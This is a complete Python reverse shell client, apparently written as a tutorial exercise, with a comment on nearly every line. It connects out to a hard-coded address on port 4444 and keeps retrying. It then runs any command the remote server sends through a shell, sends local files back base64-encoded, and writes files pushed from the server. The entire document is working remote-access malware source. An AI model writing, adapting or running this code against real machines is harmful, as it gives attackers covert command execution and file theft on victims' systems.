import socket
import json
# Imports the subprocess module to run system commands.
import subprocess
import os
import base64
import time

# Defines a function to set up a connection to a server.
def server(ip, port):
    # Declares a global variable connection to be used throughout the script.
    global connection
    # Create TCP socket
    connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # Starts an infinite loop to attempt connection until successful.
    while True:
        try:
            # Connects to the server at the specified IP and port.
            connection.connect((ip, port))
            # Exits the loop if the connection is successful.
            break
        # Catches connection errors if the server is not ready.
        except ConnectionRefusedError:
            # Waits for 5 seconds before retrying the connection
            time.sleep(5)
        
# Defines a function to send data to the server.
def send(data):
    # Converts the data to a JSON string.
    json_data = json.dumps(data)
    #  Sends the JSON-encoded data to the server.
    connection.send(json_data.encode("utf-8"))

# Defines a function to receive data from the connected target.
def receive():
    # Initializes an empty string to store incoming data.
    json_data = ""
    # Starts an infinite loop to continuously receive data.
    while True:
        # Attempts to receive and decode the data.
        try:
            # Receives data from the target in chunks of 1024 bytes and decodes it.
            json_data += connection.recv(1024).decode("utf-8")
            # Attempts to decode the JSON string into a Python object and return it.
            return json.loads(json_data)
        # Catches value errors (e.g., incomplete JSON data) and continues to receive more data.
        except ValueError:
            continue

# Defines a function to continuously receive and execute commands from the server.
def run():
    # Starts an infinite loop to keep receiving commands.
    while True:
        # Receives a command from the server.
        command = receive()
        # Checks if the command is 'exit'.
        if command == "exit":
            # Exits the loop, terminating the function.
            break
        # Checks if the command is 'cd' to change the directory.
        elif command[:2] == "cd" and len(command) > 1:
            # Changes the current working directory to the specified path.
            os.chdir(command[3:])
        # Checks if the command is 'download'.
        elif command[:8] == "download":
            # Opens the specified file in read-binary mode.
            with open(command[9:], "rb") as f:
                # Reads the file, encodes it in base64, and sends it to the server.
                send(base64.b64encode(f.read()).decode("utf-8"))
        # Checks if the command is 'upload'.
        elif command[:6] == "upload":
            # Opens the specified file in write-binary mode.
            with open(command[7:], "wb") as f:
                # Receives the file data from the server.
                file_data = receive()
                # Decodes the base64-encoded data and writes it to the file.
                f.write(base64.b64decode(file_data))
        else:
            # Runs the command in a subprocess.
            process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stdin=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
            # Reads the output and error streams of the subprocess.
            result = process.stdout.read() + process.stderr.read()
            # Sends the result back to the server.
            send(result)

# local ip from cmd, port number can be anything
server("192.168.0.36", 4444)
run()